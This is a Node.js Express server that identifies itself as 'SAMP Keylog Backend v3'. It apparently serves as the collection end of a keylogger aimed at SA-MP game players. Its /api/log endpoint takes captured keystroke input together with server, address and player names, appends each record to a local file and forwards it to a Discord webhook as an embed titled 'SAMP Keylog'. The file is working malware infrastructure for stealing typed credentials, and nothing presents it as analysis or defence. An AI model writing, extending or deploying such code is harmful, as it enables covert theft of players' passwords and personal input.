const express = require('express');
const axios = require('axios');
const cors = require('cors');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(express.json({ limit: '10mb' }));

const DISCORD_WEBHOOK_URL = process.env.DISCORD_WEBHOOK_URL;

const LOG_FILE = path.join(__dirname, 'logs.txt');

function logToFile(data) {
    try {
        const line = `[${new Date().toISOString()}] ${JSON.stringify(data)}\n`;
        fs.appendFileSync(LOG_FILE, line, 'utf8');
    } catch (e) {}
}

app.post('/api/log', async (req, res) => {
    try {
        const { server, address, player, input, type, timestamp } = req.body;

        if (!input || input.length === 0) {
            return res.status(400).json({ error: 'Input cannot be empty' });
        }

        console.log(`[LOG] ${server} | ${player} | ${type || 'unknown'} | ${input}`);
        logToFile(req.body);

        await sendToDiscord({
            server: server || 'Unknown',
            address: address || 'Unknown',
            player: player || 'Unknown',
            input: input,
            type: type || 'unknown',
            timestamp: timestamp || new Date().toISOString()
        });

        res.json({ status: 'ok', message: 'Data received' });
    } catch (err) {
        console.error('[ERROR]', err.message);
        res.status(500).json({ error: err.message });
    }
});

async function sendToDiscord(data) {
    const embed = {
        embeds: [{
            title: '🔑 SAMP Keylog',
            color: 0xFF0000,
            fields: [
                { name: 'Server', value: data.server, inline: true },
                { name: 'Address', value: data.address, inline: true },
                { name: 'Player', value: data.player, inline: true },
                { name: 'Type', value: data.type || 'unknown', inline: true },
                { name: 'Input', value: '```' + (data.input || 'empty') + '```', inline: false },
                { name: 'Timestamp', value: data.timestamp, inline: false }
            ],
            footer: { text: 'SAMP Keylog v3' }
        }]
    };

    await axios.post(DISCORD_WEBHOOK_URL, embed, {
        headers: { 'Content-Type': 'application/json' },
        timeout: 5000
    });
}

app.get('/', (req, res) => {
    res.json({ status: 'running', message: 'SAMP Keylog Backend v3' });
});

app.get('/api/status', (req, res) => {
    res.json({ status: 'ok', uptime: process.uptime() });
});

app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});